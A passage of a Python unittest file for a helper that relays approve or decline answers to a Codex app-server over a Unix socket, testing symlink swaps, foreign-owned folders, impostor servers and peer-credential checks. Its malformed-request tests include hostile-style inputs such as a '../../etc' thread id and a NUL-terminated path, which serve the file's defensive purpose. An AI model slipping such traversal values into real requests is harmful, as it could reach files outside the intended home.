            self.assertEqual(self.found(layout), "misplaced", end)
        # Another home's server, with nothing at this home's own place.
        server = FakeCodex(layout=CodexLayout(home="other"))
        layout = CodexLayout(server.layout.base, "mine")
        layout.relink(server.layout.socket)
        self.assertEqual(self.found(layout), "misplaced")
        self.assertFalse(server.finish().connected)

    def test_a_server_in_the_wrong_place_is_refused(self):
        # Something unexpected in the server's place says nothing about who
        # holds the session, and nothing connects to it.
        def another_homes(layout):
            layout.relink(CodexLayout(layout.base, "other").socket)

        def a_file(layout):
            os.unlink(layout.link)
            open(layout.link, "w").close()

        def a_pipe(layout):
            os.unlink(layout.link)
            os.mkfifo(layout.link, 0o600)

        def a_folder(layout):
            os.unlink(layout.link)
            os.mkdir(layout.link, 0o700)

        def a_folder_link(layout):
            os.rename(layout.folder, layout.base + "/moved")
            os.symlink(layout.base + "/moved", layout.folder)

        def a_file_for_the_folder(layout):
            os.rename(layout.folder, layout.base + "/moved")
            open(layout.folder, "w").close()
            os.chmod(layout.folder, 0o700)
        for name, change in (
                ("a link to another home's server", another_homes),
                ("a file where the link should be", a_file), ("a pipe where the link should be", a_pipe),
                ("a folder where the link should be", a_folder),
                ("a relative link", lambda layout: layout.relink("../../.." + layout.socket[len(layout.base):])),
                ("a folder others can enter", lambda layout: os.chmod(layout.folder, 0o755)),
                ("a folder that is a link", a_folder_link), ("a folder that is a file", a_file_for_the_folder)):
            server = FakeCodex()
            change(server.layout)
            self.assertEqual(self.exchange(server), "misplaced", name)
            self.assertFalse(server.finish().connected, name)
        layout = self.laid_out()
        open(layout.socket, "w").close()
        self.assertEqual(self.found(layout), "misplaced")

    def test_what_somebody_else_put_there_is_refused(self):
        # Anyone can make a folder of that name in /tmp before Codex does.
        real = os.lstat

        def owned_by_another(place):
            def lstat(path):
                info = real(path)
                return os.stat_result(info[:4] + (info.st_uid + 1,) + info[5:]) if path == place else info
            return lstat
        for place, older in (("folder", False), ("socket", False), ("socket", True)):
            server = FakeCodex(layout=CodexLayout(older=older))
            with mock.patch.object(codex.os, "lstat", owned_by_another(getattr(server.layout, place))):
                self.assertEqual(self.exchange(server), "misplaced", (place, older))
            self.assertFalse(server.finish().connected, (place, older))

    @unittest.skipIf(os.geteuid() == 0, "root can look anywhere")
    def test_a_place_that_cannot_be_read_is_not_nothing(self):
        # It may well hold the server.
        server = FakeCodex()
        for closed in (server.layout.control, server.layout.codex_home, server.layout.folder):
            os.chmod(closed, 0)
            word = self.exchange(server)
            os.chmod(closed, 0o700)
            # A folder closed to its owner as well is not as Codex makes it.
            self.assertEqual(word, "misplaced" if closed == server.layout.folder else "unchecked", closed)
        self.assertFalse(server.finish().connected)
        # Nor is what a link leads to in a folder that cannot be looked into,
        # or a home behind more links than can be followed.
        layout = self.laid_out()
        closed = "%s/codex-daemon-%d" % (layout.base, os.geteuid() + 1)
        os.mkdir(closed, 0)
        self.addCleanup(os.chmod, closed, 0o700)
        layout.relink(closed + "/" + self.NAME)
        self.assertEqual(self.found(layout), "misplaced")
        for at in range(1200):
            os.symlink("%s/link%d" % (layout.base, at + 1), "%s/link%d" % (layout.base, at))
        os.symlink(layout.base + "/link1200", layout.base + "/link1200")
        self.assertEqual(self.found(layout, codex_home=layout.base + "/link0"), "unchecked")
        # Not even whether Codex's folder is there.
        layout, closed = self.laid_out(), self.laid_out()
        layout.relink(closed.folder + "/" + self.NAME)
        os.chmod(closed.base, 0)
        self.addCleanup(os.chmod, closed.base, 0o700)
        self.assertEqual(self.found(layout, closed.base), "misplaced")
        # A socket in the home itself, or one by a path longer than any
        # socket's may be, which its server knew by a shorter one.
        server = FakeCodex(layout=CodexLayout(older=True))
        os.chmod(server.layout.control, 0)
        word = self.exchange(server)
        os.chmod(server.layout.control, 0o700)
        self.assertEqual(word, "unchecked")
        self.assertFalse(server.finish().connected)
        layout = CodexLayout(home="h" * 80, older=True)
        self.addCleanup(layout.remove)
        os.symlink(layout.control, layout.base + "/short")
        layout.listen(layout.base + "/short/app-server-control.sock").close()
        self.assertTrue(stat.S_ISSOCK(os.lstat(layout.socket).st_mode))
        self.assertEqual(self.found(layout), "unchecked")

    def test_a_server_with_no_room_for_another_client_is_not_gone(self):
        # So Linux says that its queue is full. macOS says of that what it
        # says of a socket nobody listens on.
        for code, reason in ((helper.errno.EAGAIN, "unchecked"), (helper.errno.EACCES, "unchecked"),
                             (helper.errno.ECONNREFUSED, "no_server"), (helper.errno.ENOENT, "no_server")):
            server = FakeCodex()
            with mock.patch.object(codex.socket.socket, "connect", side_effect=OSError(code, os.strerror(code))):
                self.assertEqual(self.exchange(server), reason, os.strerror(code))
            self.assertFalse(server.finish().connected)

    def test_a_stranger_on_the_socket_is_told_nothing(self):
        # The process at the other end must be the home's owner's own.
        for stranger in (os.geteuid() + 1, 0 if os.geteuid() else 1, None):
            for older in (False, True):
                server = FakeCodex(lambda visitor: visitor.read(), CodexLayout(older=older))
                with mock.patch.object(codex, "peer_owner", lambda sock: stranger):
                    self.assertEqual(self.exchange(server), "misplaced")
                server.finish()
                self.assertTrue(server.connected)
                self.assertEqual(server.messages, [])
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as alone:
            self.assertIn(codex.peer_owner(alone), (None, (1 << 32) - 1))

    def test_a_codex_home_of_somebody_elses_is_not_this_homes(self):
        # Root's own ~/.codex may be a link into a user's home. Everything
        # there would be in order, and root would be talking to their server.
        somebody_else = mock.patch.object(codex.os, "geteuid", return_value=os.geteuid() + 1)
        for older in (False, True):
            server = FakeCodex(layout=CodexLayout(older=older))
            with somebody_else:
                self.assertEqual(self.exchange(server), "misplaced")
            self.assertFalse(server.finish().connected)
        # Where nobody has a server there is none to keep from, and the
        # sessions are in their terminals.
        layout = self.laid_out()
        with somebody_else:
            self.assertEqual(self.found(layout), "no_server")
            layout.relink("%s/codex-daemon-%d/%s" % (layout.base, os.getuid(), self.NAME))
            self.assertEqual(self.found(layout), "no_server")
            os.unlink(layout.link)
            self.assertEqual(self.found(layout), "no_server")

    def test_a_server_from_before_the_link_is_answered_where_it_is(self):
        # A plain `codex` of then joins one that runs, so its sessions have no
        # terminal to be answered in either. All that is checked of a later
        # one is checked of it.
        for allow, ended in ((True, codex_ended("completed")), (False, codex_turn_ended("interrupted"))):
            server = FakeCodex(lambda visitor: visitor.serve(
                answered=lambda each: each.send(codex_resolved(), ended)), CodexLayout(older=True))
            self.assertEqual(self.exchange(server, allow=allow), "answered")
            self.assertEqual(server.finish().answers, [codex_answered("accept" if allow else "cancel")])
        for expected, play in (("not_loaded", {"reads": [codex_session({"type": "notLoaded"})]}),
                               ("different", {"asks": [codex_asks(cwd="/")]})):
            server = FakeCodex(lambda visitor: visitor.serve(**play), CodexLayout(older=True))
            self.assertEqual(self.exchange(server), expected)
            self.assertEqual(server.finish().answers, [])
        # Another home's, by its folder linked to or by its socket moved here,
        # says whose it is.
        for by_link in (True, False):
            other = CodexLayout(home="other", older=True)
            server = FakeCodex(layout=other)
            mine = CodexLayout(other.base, "mine", older=True)
            if by_link:
                os.rmdir(mine.control)
                os.symlink(other.control, mine.control)
            else:
                os.rename(other.socket, mine.socket)
            self.assertEqual(codex.exchange(self.ask(mine), lambda: self.fail("answered"), mine.base, PATIENT),
                             "misplaced", by_link)
            self.assertTrue(server.finish().connected)
            self.assertEqual(len(server.messages), 1)

    def test_a_home_reached_through_a_link_is_the_same_home(self):
        # Codex names the socket after the home's real path, and says that
        # path or the one it was started with.
        for says_real in (True, False):
            layout = CodexLayout()
            alias = layout.base + "/alias"
            os.symlink(layout.codex_home, alias)
            server = FakeCodex(lambda visitor: visitor.serve(home=layout.codex_home if says_real else alias), layout)
            self.assertEqual(self.exchange(server, codex_home=alias), "answered")
            self.assertEqual(len(server.finish().answers), 1)

    def test_a_path_the_server_names_is_never_looked_up(self):
        # Looking up a path somebody else chose can hang on a mount for good,
        # and one that leads here is still not what this home is called.
        server = FakeCodex(lambda visitor: visitor.serve(home=server.layout.base + "/other-name"))
        os.symlink(server.layout.codex_home, server.layout.base + "/other-name")
        looked, stat_of, link_of = [], os.stat, os.lstat
        with mock.patch.object(codex.os, "stat", lambda path, **more: looked.append(path) or stat_of(path, **more)), \
                mock.patch.object(codex.os, "lstat", lambda path, **more: looked.append(path) or link_of(path, **more)):
            self.assertEqual(self.exchange(server), "misplaced")
        server.finish()
        self.assertTrue(looked)
        self.assertFalse([path for path in looked if "other-name" in str(path)])

    def test_who_is_at_the_other_end_as_each_system_tells_it(self):
        class Asked(object):
            """A socket that answers one getsockopt call."""

            def __init__(self, reply):
                self.reply, self.calls = reply, []

            def getsockopt(self, *call):
                self.calls.append(call)
                if self.reply is None:
                    raise OSError(22, "Invalid argument")
                return self.reply
        # Linux: struct ucred, a pid and then unsigned ids.
        with mock.patch.object(codex.socket, "SO_PEERCRED", 17, create=True):
            for uid in (0, 1000, (1 << 32) - 2):
                sock = Asked(struct.pack("iII", 4242, uid, 100))
                self.assertEqual(codex.peer_owner(sock), uid)
                self.assertEqual(sock.calls, [(socket.SOL_SOCKET, 17, 12)])
            for reply in (None, b"", b"\0" * 8):
                self.assertIsNone(codex.peer_owner(Asked(reply)))
        # Darwin: struct xucred, its version and then the uid.
        with mock.patch.object(codex.socket, "SO_PEERCRED", None, create=True):
            sock = Asked(struct.pack("II", 0, 501) + bytes(68))
            self.assertEqual(codex.peer_owner(sock), 501)
            self.assertEqual(sock.calls, [(0, 1, 76)])
            self.assertIsNone(codex.peer_owner(Asked(None)))
        left, right = socket.socketpair()
        self.addCleanup(left.close)
        self.addCleanup(right.close)
        self.assertEqual(codex.peer_owner(left), os.geteuid())


class CodexAnswerTests(unittest.TestCase):
    """codex_answer: the request the Mac sends, and the child that carries it
    out. The child is always the home's owner, and what it says is theirs to
    choose."""

    def setUp(self):
        self.layout = CodexLayout()
        self.addCleanup(self.layout.remove)
        self.me = os.geteuid()
        for patch in (mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.layout.home}),
                      mock.patch.object(helper, "CODEX_SOCKETS", self.layout.base),
                      mock.patch.dict(helper._UNREAPED, clear=True)):
            patch.start()
            self.addCleanup(patch.stop)

    def request(self, **changes):
        return changed({"id": 1, "cmd": "codex_answer", "home": self.layout.home, "thread": CODEX_THREAD,
                        "call": "call_1", "command": "echo hi", "cwd": CODEX_FOLDER, "allow": True}, changes)

    def serve(self, script=None):
        server = FakeCodex(script, self.layout)
        self.addCleanup(server.finish)
        return server

    def answer(self, **changes):
        return helper.codex_answer(self.request(**changes))

    def said(self, outcome, reason=None):
        return {"ok": True, "outcome": outcome, "reason": reason}

    def test_an_answer_goes_through_the_request_loop(self):
        for allow, status, decision in ((True, "completed", "accept"), (False, "declined", "cancel")):
            # A name past ASCII has to survive a child that is told no locale.
            layout = CodexLayout(self.layout.base, "hom\u00e9-" + decision)
            server = FakeCodex(lambda visitor: visitor.serve(answered=lambda each: each.send(
                codex_resolved(), codex_ended(status))), layout)
            out = EventSink()
            with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": layout.home}):
                helper.main(io.StringIO(json.dumps(self.request(home=layout.home, allow=allow)) + "\n"), out)
            self.assertEqual(out.events, [dict(self.said("answered"), id=1)])
            server.thread.join(10)
            self.assertEqual(server.answers, [codex_answered(decision)])
            self.assertTrue(server.left)
            server.listener.close()

    def look(self, *threads, **changes):
        return helper.codex_waiting(changed(
            {"id": 1, "cmd": "codex_waiting", "home": self.layout.home, "threads": list(threads)}, changes))

    def test_a_look_names_the_sessions_that_wait_and_joins_none(self):
        other = CODEX_THREAD[:-1] + ("0" if CODEX_THREAD[-1] != "0" else "1")
        for name, reads, waiting in (
                ("home-a", [CODEX_WAITING], [CODEX_THREAD]),
                ("home-b", [codex_session({"type": "idle"})], []),
                ("home-c", [codex_session({"type": "active", "activeFlags": ["waitingOnUserInput"]})], []),
                ("home-d", [codex_session({"type": "notLoaded"})], [])):
            layout = CodexLayout(self.layout.base, name)
            server = FakeCodex(lambda visitor, reads=reads: visitor.serve(reads=reads), layout)
            with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": layout.home}):
                # In the case the Mac spells an id, and one the server speaks
                # of in the other's name.
                self.assertEqual(self.look(CODEX_THREAD, other, home=layout.home), {"ok": True, "waiting": waiting}, name)
            server.thread.join(10)
            self.assertTrue(server.left)
            self.assertEqual(server.answers, [])
            self.assertFalse([each for each in server.messages if "thread/resume" in each])
            server.listener.close()

    def test_a_look_goes_through_the_request_loop(self):
        server, out = self.serve(lambda visitor: visitor.serve(reads=[CODEX_WAITING])), EventSink()
        helper.main(io.StringIO(json.dumps(
            {"id": 4, "cmd": "codex_waiting", "home": self.layout.home, "threads": [CODEX_THREAD]}) + "\n"), out)
        self.assertEqual(out.events, [{"ok": True, "waiting": [CODEX_THREAD], "id": 4}])
        self.assertEqual(server.answers, [])

    def test_a_look_without_a_server_finds_nothing_waiting(self):
        self.assertEqual(self.look(CODEX_THREAD), {"ok": True, "waiting": []})

    def test_a_look_is_refused_what_it_does_not_know(self):
        malformed = {"ok": False, "error": "malformed request"}
        for changes in ({"threads": []}, {"threads": CODEX_THREAD}, {"threads": [CODEX_THREAD + "x"]}, {"threads": [7]},
                        {"threads": [CODEX_THREAD] * (helper.CODEX_LOOK_MAX + 1)}, {"home": 7}, {"allow": True}):
            self.assertEqual(self.look(CODEX_THREAD, **changes), malformed, changes)
        self.assertEqual(self.look(CODEX_THREAD, home="/nobody"), {"ok": False, "error": "not allowed"})

    def test_an_owner_whose_child_stalls_holds_a_look_up_only_so_long(self):
        # What the child says is its owner's to choose, and when.
        for said in (b"", b"1", b"11\n", b"!answered\n", b"x\n"):
            children = []

            def spawn(owner, step, target, child, said=said):
                proc = subprocess.Popen([sys.executable, "-c", (
                    "import os, sys, time; os.write(int(sys.argv[1]), %r); time.sleep(60)" % said), str(child.fileno())],
                    pass_fds=[child.fileno()], start_new_session=True)
                children.append(proc)
                return proc
            with mock.patch.object(helper, "spawn_step", spawn), mock.patch.object(helper, "CODEX_LOOK_SECONDS", 0.5):
                began = time.monotonic()
                self.assertEqual(self.look(CODEX_THREAD), {"ok": False, "error": "no word from its owner's child"}, said)
                self.assertLess(time.monotonic() - began, 20)
            self.assertIsNotNone(children[0].wait(10), "the child was left running")

    def test_a_request_is_whole_without_the_end_of_its_stream(self):
        # As a file step's job is: macOS has a reader miss the end now and
        # then, and an Approve that had arrived came to nothing.
        server = self.serve()
        with mock.patch.object(socket.socket, "shutdown", lambda sock, how: None):
            self.assertEqual(self.answer(), self.said("answered"))
        self.assertEqual(server.answers, [codex_answered()])

    def test_every_way_it_can_end_reaches_the_mac(self):
        self.assertEqual(self.answer(), self.said("not_served", "no_server"))
        for name, reason, script in (
                ("home-a", "not_loaded", lambda visitor: visitor.serve(reads=[codex_session({"type": "notLoaded"})])),
                ("home-b", "different", lambda visitor: visitor.serve(asks=[codex_asks(cwd="/")])),
                ("home-c", "overtaken", lambda visitor: visitor.serve(answered=lambda each: each.send(
                    codex_resolved(), codex_ended("declined"))))):
            layout = CodexLayout(self.layout.base, name)
            server = FakeCodex(script, layout)
            with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": layout.home}):
                self.assertEqual(self.answer(home=layout.home), self.said(helper.CODEX_REASONS[reason], reason))
            server.thread.join(10)
            server.listener.close()

    def test_a_host_with_an_older_codex_is_answered_too(self):
        # And once its server is gone, the socket it left in the home sends
        # nobody away from the terminal.
        layout = CodexLayout(self.layout.base, "home-d", older=True)
        server = FakeCodex(layout=layout)
        with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": layout.home}):
            self.assertEqual(self.answer(home=layout.home), self.said("answered"))
            server.thread.join(10)
            server.listener.close()
            self.assertEqual(server.answers, [codex_answered()])
            self.assertTrue(os.path.exists(layout.socket))
            self.assertEqual(self.answer(home=layout.home), self.said("not_served", "no_server"))

    def test_the_reasons_are_a_closed_list(self):
        # The Mac has a sentence for each, and the exchange can end in no
        # word that is not here, nor is there one it never ends in.
        self.assertEqual(set(helper.CODEX_REASONS.values()), {"not_served", "refused", "unconfirmed"})
        source = helper.CODEX_SOURCE
        said = set(re.findall(r'Stop\("(\w+)"', source)) | set(re.findall(r'(?:return|else) "(\w+)"', source))
        self.assertEqual(said - {"answered", "cancel"}, set(helper.CODEX_REASONS))
        for outcome, reasons in (("not_served", {"no_server", "not_loaded"}),
                                 ("unconfirmed", {"unconfirmed", "overtaken", "stopped"})):
            self.assertEqual(set(r for r, o in helper.CODEX_REASONS.items() if o == outcome), reasons)

    def test_a_malformed_request_starts_nothing(self):
        long = helper.CODEX_COMMAND_MAX
        with mock.patch.object(helper, "spawn_step", side_effect=AssertionError("started")):
            for changes in (
                    {"home": None}, {"home": 7}, {"home": ABSENT}, {"home": ["/home/a"]},
                    {"thread": None}, {"thread": ""}, {"thread": "nope"}, {"thread": "../../etc"},
                    {"thread": CODEX_THREAD.replace("-", "")}, {"thread": CODEX_THREAD + "\n"},
                    {"thread": CODEX_THREAD[:-1] + "\u0661"}, {"thread": ABSENT},
                    {"call": ""}, {"call": 7}, {"call": False}, {"call": ABSENT}, {"call": "x" * (long + 1)},
                    {"command": None}, {"command": ["echo", "hi"]}, {"command": ABSENT},
                    {"command": "x" * (long + 1)}, {"command": "\u00e9" * (long // 2 + 1)}, {"command": "\ud800"},
                    {"cwd": None}, {"cwd": ""}, {"cwd": "work/project"}, {"cwd": "~"}, {"cwd": ABSENT},
                    {"cwd": "/" + "x" * long}, {"cwd": "/\udcff"},
                    {"allow": None}, {"allow": 1}, {"allow": 0}, {"allow": "true"}, {"allow": ABSENT},
                    # What a newer Mac asks to have checked as well, this one
                    # cannot check.
                    {"turn": "t"}, {"codex_home": "/x"}, {"base": "/x"}):
                self.assertEqual(self.answer(**changes), {"ok": False, "error": "malformed request"}, changes)

    def test_only_a_home_of_this_helpers_is_served(self):
        refused = {"ok": False, "error": "not allowed"}
        other = CodexLayout(self.layout.base, "other")
        os.symlink(self.layout.home, self.layout.base + "/link")
        with mock.patch.object(helper, "spawn_step", side_effect=AssertionError("started")):
            for home in (other.home, "/", "", "home", "relative/home", self.layout.home + "/../other",
                         self.layout.home + "/.codex", self.layout.home + "\x00", self.layout.base + "/link",
                         "/nowhere"):
                self.assertEqual(self.answer(home=home), refused, home)
            # Its owner is somebody else, or cannot be told, by root either.
            for me, uid in ((self.me, self.me + 1), (self.me, None), (0, None)):
                with mock.patch.object(helper, "home_owner", return_value=("b", uid, 0)), \
                        mock.patch.object(helper.os, "geteuid", return_value=me):
                    self.assertEqual(self.answer(), refused, (me, uid))
        # By its own spelling or by its real path, as the snapshot has it.
        with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.layout.base + "/link"}):
            for home in (self.layout.base + "/link", self.layout.home):
                self.assertEqual(self.answer(home=home), self.said("not_served", "no_server"), home)

    def test_a_session_is_named_the_way_codex_does(self):
        # Foundation writes an id in upper case, Codex in lower.
        server = self.serve()
        self.assertEqual(self.answer(thread=CODEX_THREAD.upper()), self.said("answered"))
        self.assertIn(CODEX_THREAD, server.messages[2])

    def test_the_request_is_in_no_ones_process_list(self):
        # Anyone on the host can read a process's arguments, and its own
        # user's other programs its environment.
        started, start = [], helper.start_child

        def watched(argv, seconds, key, **options):
            started.append((argv, options))
            return start(argv, seconds, key, **options)
        command = "echo a-command-nobody-else-may-read"
        server = self.serve(lambda visitor: visitor.serve(asks=[codex_asks(
            command="/bin/bash -lc '%s'" % command)]))
        with mock.patch.object(helper, "start_child", watched):
            self.assertEqual(self.answer(command=command), self.said("answered"))
        self.assertEqual(server.answers, [codex_answered()])
        ((argv, options),) = started
        shown = json.dumps([argv, options["env"], options["cwd"]])
        for secret in ("nobody-else", CODEX_THREAD, CODEX_FOLDER, "call_1", self.layout.home):
            self.assertNotIn(secret, shown)
        self.assertEqual(options["stdin"], subprocess.DEVNULL)

    def test_root_starts_it_as_the_homes_owner(self):
        # And does nothing in the home itself: it only names it.
        started = []

        class Recorded(subprocess.Popen):
            def __init__(self, argv, **options):
                started.append(options)
                raise OSError(11, "Resource temporarily unavailable")
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        opened = mock.Mock(side_effect=AssertionError("root opened something"))
        with mock.patch.object(subprocess, "Popen", Recorded), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500]), \
                mock.patch.object(helper.os, "open", opened), mock.patch.object(helper.os, "readlink", opened), \
                mock.patch.object(helper.os, "listdir", opened), mock.patch.object(helper.os, "scandir", opened):
            answer = self.answer()
        self.assertEqual(answer, {"ok": False, "error": "cannot start an exchange as the owner: "
                                                        "Resource temporarily unavailable"})
        (options,) = started
        self.assertEqual([options[name] for name in ("user", "group", "extra_groups")], [self.me, 1500, [1500]])
        self.assertTrue(options["start_new_session"])

    def test_one_that_cannot_be_started_sent_nothing(self):
        for error in (OSError(11, "Resource temporarily unavailable"), helper.ChildrenStuck("step did not start"),
                      ValueError("bad")):
            before = open_descriptors()
            with mock.patch.object(helper, "spawn_step", side_effect=error):
                answer = self.answer()
            self.assertFalse(answer["ok"])
            self.assertNotIn("outcome", answer)
            self.assertEqual(open_descriptors(), before)
        # Nor is another started for an owner whose last ones never ended.
        helper._UNREAPED[self.me, helper.STEP_NAME] = [mock.Mock(poll=lambda: None)] * helper.MAX_UNREAPED
        with mock.patch.object(helper, "spawn_step", side_effect=AssertionError("started")):
            self.assertFalse(self.answer()["ok"])

    def stand_in(self, act):
        """codex_answer's reply when `act` takes the place of its child."""
        step = StandInStep(act)
        with mock.patch.object(helper, "spawn_step", step):
            answer = self.answer()
        step.thread.join(5)
        self.assertFalse(step.thread.is_alive())
        return answer

    def read_job(self, sock):
        data = b""
        while not data.endswith(b"}"):
            data += sock.recv(65536)
        self.assertEqual(int.from_bytes(data[:8], "big"), len(data) - 8)
        return json.loads(data[8:])

    def test_a_child_says_nothing_but_the_words_of_the_list(self):
        for reason, outcome in helper.CODEX_REASONS.items():
            word = (b"!" if outcome == "unconfirmed" else b"") + reason.encode("ascii") + b"\n"
            self.assertEqual(self.stand_in(lambda sock: (self.read_job(sock), sock.sendall(word))),
                             self.said(outcome, reason))
        self.assertEqual(self.stand_in(lambda sock: (self.read_job(sock), sock.sendall(b"!answered\n"))),
                         self.said("answered"))
        # Its owner may take it over, and one that says what no exchange can
        # end in may have sent the answer all the same. Nothing of what it
        # said goes any further.
        for said in (b"!", b"answered\n", b"!gone\n", b"!!answered\n", b"!answered", b"gone", b"gone\ngone\n",
                     b"GONE\n", b" gone\n", b"unconfirmed\n", b"overtaken\n", b"no such word\n", b"\n", b"\0", b"\xff",
                     b'{"outcome": "answered"}\n', b"!answered\n\n", b"x" * 65, b"y" * (1 << 20)):
            self.assertEqual(self.stand_in(lambda sock: (self.read_job(sock), sock.sendall(said))),
                             self.said("unconfirmed", "unconfirmed"), said[:40])

    def test_a_child_that_ends_without_a_word_sent_nothing(self):
        # It says so before the answer goes out.
        for act in (self.read_job, lambda sock: None):
            self.assertEqual(self.stand_in(act), self.said("refused", "unchecked"))

    def held_up(self, act, seconds=0.3, at_the_end=b"", **changes):
        """The reply about a child that does `act` and then nothing more, until
        it is killed, but for what it says just before that. It must not have
        taken much longer than `seconds`."""
        killed = threading.Event()
        self.addCleanup(killed.set)

        class Stalled(StandInStep):
            def kill(self):
                self.sock.sendall(at_the_end)
                killed.set()
                StandInStep.kill(self)

            def wait(self, timeout=None):
                if not killed.wait(timeout):
                    raise subprocess.TimeoutExpired("step", timeout)
                return StandInStep.wait(self)
        step = Stalled(lambda sock: (act(sock), killed.wait(30)))
        began = time.monotonic()
        with mock.patch.object(helper, "CODEX_SECONDS", seconds), mock.patch.object(helper, "spawn_step", step):
            answer = self.answer(**changes)
        self.assertLess(time.monotonic() - began, seconds + 3)
        self.assertTrue(killed.is_set())
        return answer

    def test_a_child_that_falls_silent_is_killed(self):
        for said, reason in ((b"", "slow"), (b"!", "unconfirmed"), (b"!answ", "unconfirmed"),
                             (b"gone", "unconfirmed")):
            answer = self.held_up(lambda sock: (self.read_job(sock), sock.sendall(said)))
            self.assertEqual(answer, self.said(helper.CODEX_REASONS[reason], reason), said)
        # Its last word stands, whatever it goes on to do, and so does what
        # it says as its time is up.
        self.assertEqual(self.held_up(lambda sock: (self.read_job(sock), sock.sendall(b"gone\n"))),
                         self.said("refused", "gone"))
        self.assertEqual(self.held_up(self.read_job, at_the_end=b"!"), self.said("unconfirmed", "unconfirmed"))

    def test_a_child_never_stretches_the_time(self):
        # By a byte now and then, or by not reading what it is sent.
        def trickle(sock):
            self.read_job(sock)
            while True:
                sock.sendall(b"x")
                time.sleep(0.25)
        self.assertEqual(self.held_up(trickle), self.said("unconfirmed", "unconfirmed"))
        self.assertEqual(self.held_up(lambda sock: None, command="x" * helper.CODEX_COMMAND_MAX),
                         self.said("refused", "slow"))

    def test_a_child_that_talks_without_end_is_not_heard_out(self):
        def flood(sock):
            self.read_job(sock)
            while True:
                sock.sendall(b"x" * 65536)
        began = time.monotonic()
        self.assertEqual(self.stand_in(flood), self.said("unconfirmed", "unconfirmed"))
        # No word is that long, so it is not a matter of time.
        self.assertLess(time.monotonic() - began, helper.CODEX_SECONDS - 1)

    def test_a_child_that_cannot_be_reaped_is_left_behind_and_counted(self):
        # Its user may hold it up: every request after costs them alone.
        steps = StuckStep("")
        self.addCleanup(steps.close)
        with mock.patch.object(helper, "spawn_step", lambda owner, kind, directory, child: (
                steps.children.append(child.dup()), steps)[1]), \
                mock.patch.object(helper, "CODEX_SECONDS", 0.1), mock.patch.object(helper, "REAP_SECONDS", 0.05):
            for _ in range(helper.MAX_UNREAPED):
                self.assertEqual(self.answer(), self.said("refused", "slow"))
            for _ in range(3):
                self.assertFalse(self.answer()["ok"])
        self.assertEqual(len(steps.children), helper.MAX_UNREAPED)

    def test_a_real_child_killed_on_its_way(self):
        # Whether its answer had gone out decides what is said of it.
        def killing(visitor):
            os.kill(helper.peer_pid(visitor.sock), signal.SIGKILL)
            visitor.listen_to_the_end()
        for name, when, reason in (("home-a", "before_hello", "unchecked"), ("home-b", "answered", "unconfirmed")):
            layout = CodexLayout(self.layout.base, name)
            server = FakeCodex(lambda visitor: visitor.serve(**{when: killing}), layout)
            with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": layout.home}):
                self.assertEqual(self.answer(home=layout.home), self.said(helper.CODEX_REASONS[reason], reason))
            server.thread.join(10)
            self.assertEqual(len(server.answers), reason == "unconfirmed")
            server.listener.close()

    def test_a_real_child_that_its_server_keeps_waiting(self):
        # A server that says nothing more. The child may still be on its way
        # there when its time is up, and either way nothing was sent.
        server = self.serve(lambda visitor: visitor.upgrade())
        began = time.monotonic()
        with mock.patch.object(helper, "CODEX_SECONDS", 0.5):
            self.assertEqual(self.answer(), self.said("refused", "slow"))
        self.assertLess(time.monotonic() - began, 5)
        self.assertEqual(server.answers, [])
        self.assertEqual(helper._UNREAPED, {})

    def test_an_owner_who_moves_things_about_gains_nothing(self):
        # Another of their homes, with a server that would say yes to
        # anything, and the link and the folder changed for it while the child
        # is at work.
        decoy = CodexLayout(self.layout.base, "decoy")
        impostor = FakeCodex(layout=decoy)
        folder, socket_name = self.layout.folder, os.path.basename(decoy.socket)

        def swap(visitor):
            # The child is connected. Now all that it looked at leads
            # elsewhere.
            self.layout.relink(decoy.socket)
            os.rename(folder, folder + "-old")
            os.mkdir(folder, 0o700)
            os.rename(folder + "-old/" + socket_name, decoy.socket)
            visitor.serve()
        server = self.serve(swap)
        self.assertEqual(self.answer(), self.said("answered"))
        self.assertEqual(server.answers, [codex_answered()])
        # Looked at afresh, the link leads to another home's server.
        self.assertEqual(self.answer(), self.said("refused", "misplaced"))
        self.assertFalse(impostor.connected)
        # That server, put in this one's place, says whose it is.
        os.rename(decoy.socket, self.layout.socket)
        self.layout.relink(self.layout.socket)
        self.assertEqual(self.answer(), self.said("refused", "misplaced"))
        impostor.stopping.set()
        impostor.thread.join(10)
        impostor.listener.close()
        self.assertTrue(impostor.connected)
        self.assertEqual(impostor.answers, [])

    def test_what_the_server_says_goes_no_further(self):
        # Not in the reply, nor in what the next snapshot warns of.
        words = "words-of-the-server"
        server = self.serve(lambda visitor: visitor.serve(reads=[codex_error(words, data={"reason": words})]))
        out = EventSink()
        with mock.patch.object(helper, "agent_processes", return_value=[]):
            helper.main(io.StringIO(json.dumps(self.request()) + '\n{"id": 2, "cmd": "snapshot"}\n'), out)
        self.assertEqual([event["id"] for event in out.events], [1, 2])
        self.assertEqual(out.events[0], dict(self.said("refused", "unclear"), id=1))
        self.assertNotIn(words, json.dumps(out.events))
        self.assertTrue(server.connected)

    def test_no_error_past_the_start_reads_as_nothing_sent(self):
        # serve_requests would tell the Mac of one as "internal error", which
        # is how it learns that nothing was asked of any server.
        pair = socket.socketpair

        class Failing(object):
            """The parent's end of the pair, which fails once it has heard
            something, as nobody foresaw."""

            def __init__(self, sock):
                self.sock, self.heard = sock, b""

            def __getattr__(self, name):
                return getattr(self.sock, name)

            def recv(self, size):
                if self.heard:
                    raise MemoryError()
                self.heard = self.sock.recv(size)
                return self.heard
        for said, expected in ((b"!", ("unconfirmed", "unconfirmed")), (b"!answered\n", ("answered", None))):
            step = StandInStep(lambda sock: (self.read_job(sock), sock.sendall(said)))
            with mock.patch.object(helper, "spawn_step", step), \
                    mock.patch.object(helper.socket, "socketpair", lambda *more: (
                        lambda parent, child: (Failing(parent), child))(*pair(*more))):
                self.assertEqual(self.answer(), self.said(*expected))
            step.thread.join(5)


class ApplyTests(unittest.TestCase):
    """`swarmbar-helper.py apply <blob>`: the pasted-command path."""

    def setUp(self):
